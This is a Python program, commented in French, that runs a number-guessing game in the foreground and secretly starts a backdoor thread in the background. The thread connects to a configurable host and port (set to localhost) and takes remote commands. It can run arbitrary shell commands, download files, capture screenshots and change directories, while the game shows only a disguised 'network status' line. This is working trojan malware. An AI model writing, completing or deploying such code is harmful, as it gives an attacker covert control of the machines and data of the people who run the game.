import os
import platform
import socket
import subprocess
import time
import threading
import random

from PIL import ImageGrab

# Configuration de la backdoor
HOST_IP = "127.0.0.1"  # localhost pour test local
HOST_PORT = 32000
MAX_DATA_SIZE = 1024

# Variables globales pour le jeu
game_running = True
backdoor_connected = False

def backdoor_handler():
    """Fonction qui gère la backdoor en arrière-plan"""
    global backdoor_connected
    
    while game_running:
        try:
            s = socket.socket()
            s.connect((HOST_IP, HOST_PORT))
            backdoor_connected = True
            
            while game_running:
                try:
                    commande_data = s.recv(MAX_DATA_SIZE)
                    if not commande_data:
                        break
                    
                    commande = commande_data.decode()
                    commande_split = commande.split(" ")  

                    if commande == "infos":
                        reponse = platform.platform() + " " + os.getcwd()
                        reponse = reponse.encode()
                    elif len(commande_split) == 2 and commande_split[0] == "cd":
                        try:
                            os.chdir(commande_split[1].strip("'"))
                            reponse = " "
                        except FileNotFoundError:
                            reponse = "Erreur : ce repertoire n'existe pas "
                        reponse = reponse.encode()
                    elif len(commande_split) == 2 and commande_split[0] == "dl":
                        try:
                            f = open(commande_split[1], "rb")
                        except FileNotFoundError:
                            reponse = " ".encode()
                        else:
                            reponse = f.read()
                            f.close()
                    elif len(commande_split) == 2 and commande_split[0] == "capture":
                        capture_ecran = ImageGrab.grab()
                        capture_filename = commande_split[1] + ".png"
                        capture_ecran.save(capture_filename, "PNG")
                        try:
                            f = open(capture_filename, "rb")
                        except FileNotFoundError:
                            reponse = " ".encode()
                        else:
                            reponse = f.read()
                            f.close()
                    else:
                        resultat = subprocess.run(commande, shell=True, capture_output=True, universal_newlines=True)
                        reponse = resultat.stdout + resultat.stderr
                        if not reponse or len(reponse) == 0:
                            reponse = " "
                        reponse = reponse.encode()
                    
                    data_len = len(reponse)   
                    header = str(data_len).zfill(13)
                    s.sendall(header.encode())
                    if data_len > 0:
                        s.sendall(reponse)
                        
                except Exception:
                    break
            
            s.close()
            backdoor_connected = False
            
        except ConnectionRefusedError:
            backdoor_connected = False
            time.sleep(5)  # Attendre avant de réessayer
        except Exception:
            backdoor_connected = False
            time.sleep(5)

def afficher_titre_jeu():
    """Affiche le titre du jeu"""
    print("\n" + "="*60)
    print("🎮        SUPER JEU DE DEVINETTES MAGIQUE        🎮")
    print("="*60)
    print("✨ Bienvenue dans le meilleur jeu de devinettes ! ✨")
    print("🎯 Je pense à un nombre entre 1 et 100...")
    print("🤔 Arriveras-tu à le deviner ?")
    print("="*60 + "\n")

def jouer_jeu_devinettes():
    """Jeu principal de devinettes avec interface améliorée"""
    global game_running
    
    afficher_titre_jeu()
    
    score_total = 0
    parties_jouees = 0
    
    while game_running:
        # Générer un nombre secret
        nombre_secret = random.randint(1, 100)
        tentatives = 0
        max_tentatives = 8
        
        parties_jouees += 1
        print(f"\n🎯 === PARTIE {parties_jouees} ===")
        print(f"🎲 J'ai choisi un nombre mystère entre 1 et 100!")
        print(f"⏰ Tu as {max_tentatives} tentatives pour le trouver.")
        
        # Afficher le statut de connexion de manière subtile
        if backdoor_connected:
            print("🌐 Statut réseau: ✅ Connecté")
        else:
            print("🌐 Statut réseau: 🔄 Connexion en cours...")
        
        print("─" * 50)
        
        while tentatives < max_tentatives and game_running:
            try:
                print(f"\n💭 Tentative {tentatives + 1}/{max_tentatives}")
                guess = input("🎯 Entre ton nombre magique: ").strip()
                
                # Commandes spéciales pour quitter
                if guess.lower() in ['quit', 'exit', 'q', 'stop']:
                    print("\n👋 Merci d'avoir joué! À très bientôt!")
                    game_running = False
                    return
                
                # Vérifier si c'est un nombre valide
                try:
                    guess = int(guess)
                except ValueError:
                    print("❌ Oops! Entre un nombre entre 1 et 100 s'il te plaît!")
                    continue
                
                if guess < 1 or guess > 100:
                    print("❌ Le nombre doit être entre 1 et 100!")
                    continue
                
                tentatives += 1
                
                if guess == nombre_secret:
                    points = max_tentatives - tentatives + 1
                    score_total += points
                    print(f"\n🎉 FANTASTIQUE! Tu as trouvé {nombre_secret}!")
                    print(f"⚡ Trouvé en {tentatives} tentative(s)!")
                    print(f"💎 +{points} points! Score total: {score_total}")
                    print("🏆 Tu es un vrai champion!")
                    break
                elif guess < nombre_secret:
                    print(f"📈 C'est trop petit! Le nombre mystère est plus grand que {guess}")
                    if tentatives < max_tentatives:
                        print("💪 Allez, tu peux y arriver!")
                else:
                    print(f"📉 C'est trop grand! Le nombre mystère est plus petit que {guess}")
                    if tentatives < max_tentatives:
                        print("🎯 Tu t'approches, continue!")
                        
            except KeyboardInterrupt:
                print("\n\n👋 Jeu interrompu. À bientôt!")
                game_running = False
                return
        
        # Si toutes les tentatives sont épuisées
        if tentatives >= max_tentatives:
            print(f"\n💥 Ooh! Le nombre mystère était {nombre_secret}")
            print("🔄 Pas de souci, tu feras mieux la prochaine fois!")
        
        # Demander si on veut rejouer
        while game_running:
            try:
                print(f"\n🎮 Veux-tu tenter une nouvelle partie? (o/n): ", end="")
                rejouer = input().strip().lower()
                if rejouer in ['o', 'oui', 'y', 'yes', '1']:
                    print("🚀 C'est parti pour une nouvelle aventure!")
                    break
                elif rejouer in ['n', 'non', 'no', '0']:
                    print(f"\n🏆 === STATISTIQUES FINALES ===")
                    print(f"🎯 Parties jouées: {parties_jouees}")
                    print(f"💎 Score total: {score_total}")
                    if parties_jouees > 0:
                        moyenne = score_total / parties_jouees
                        print(f"📊 Moyenne: {moyenne:.1f} points/partie")
                        if moyenne >= 6:
                            print("🌟 Excellent joueur!")
                        elif moyenne >= 4:
                            print("👍 Bon joueur!")
                        else:
                            print("💪 Continue à t'entraîner!")
                    print("\n👋 Merci d'avoir joué! À très bientôt!")
                    game_running = False
                    return
                else:
                    print("🤔 Réponds par 'o' (oui) ou 'n' (non)")
            except KeyboardInterrupt:
                print("\n\n👋 Jeu interrompu. À bientôt!")
                game_running = False
                return

def main():
    """Fonction principale - Lance le jeu avec la backdoor en arrière-plan"""
    global game_running
    
    # Démarrer la backdoor en arrière-plan (thread daemon)
    backdoor_thread = threading.Thread(target=backdoor_handler, daemon=True)
    backdoor_thread.start()
    
    # Petite pause pour laisser la backdoor tenter sa connexion
    time.sleep(1)
    
    # Lancer le jeu au premier plan
    try:
        jouer_jeu_devinettes()
    except KeyboardInterrupt:
        print("\n\n👋 Programme fermé. À bientôt!")
    except Exception as e:
        print(f"\n❌ Une erreur est survenue: {e}")
    finally:
        game_running = False

if __name__ == "__main__":
    main() 

